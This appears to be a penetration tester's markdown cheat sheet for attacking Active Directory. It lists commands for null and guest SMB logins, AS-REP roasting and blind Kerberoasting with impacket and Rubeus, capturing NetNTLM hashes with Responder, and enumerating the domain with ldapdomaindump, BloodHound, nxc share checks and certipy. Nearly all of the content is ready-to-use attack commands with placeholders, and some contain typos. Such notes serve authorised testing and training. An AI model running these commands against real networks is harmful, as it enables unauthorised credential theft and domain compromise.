# Active Directory Methodology

- Start with initial nmap 
- Check for Kerberos port 88 and LDAP -> This host is the DC
- Check for OS System of the Hosts




## No Credentials

- If doing Assesment without initial Credentials then you have to take another path.

**Check for Anonymous Login / Guest Login**

```bash
nxc smb -u 'guest' -p '' # or -u '' for null session

enum4linux -u 'guest' -p ''
``` 

**ASReproasting**

Remote Linux

```bash
# impacket
impacket-getNPUsers <domain>/ -userfile users.txt -format hashcat -outputfile output.txt

# nxc
nxc ldap <dc_ip> -u ./users.txt -p '' --areproast out.txt
``` 

Windows

```powershell
.\Rubeus.exe areproast /format:hashcat
```


**Blind Kerberoasting**

Remote Linux 

```
impacket-GetUserSPNs.py -no-preauth "<asrep_user>" -dc-host "<dc>" "<domain>"/ -usersfile ./users.txt
```

Windows

```
.\Rubeus.exe kerberoast /domain:<domain> /dc:<dc_ip> /nopreauth: <asrep_user> /spns:users.txt
```

**Coercing**

Try to catch NetNTLM Hashes send through the network (requires access to the network)

```bash 
# --lm to downgrade hashes
responder -l <int> 
```

If there were no credentials, then return to other services.

## Emumeration

**1. Dump of ldap for first overview of domain**

```
ldapdomaindump --no-json --no-grep -o ldap_dump -r <dc_ip> -u <domain>\<user> -p '<password>'
```

**Check:** 
- Domain policy -> Account Lockout Policies
- Password complexity -> is password spraying possible? 

- User descriptions for credentials
- Groups
- Check if there are equally named admin accounts for users (example: tom and tom_admin)

**2. Dump Bloodhound**

```
bloodhound-python -u <user> -d <domain> -p <password> -c all -ns <dc_ip>
```

```
ldapdomaindump --no-json --no-grep -o ldap_dump -r <DC_IP> -u <DOMAIN>\<USER> -p '<PASSWORD>'
```


**3. Check Shares**

```
nxc smb <IP> -u '<user>' -p '<password> --shares
```

**4. Check AD CS**

```
certipy-ad find -vulnerable -stdout -u '<USER>' -p '<PASSWORD>' -dc-ip <DC>
```

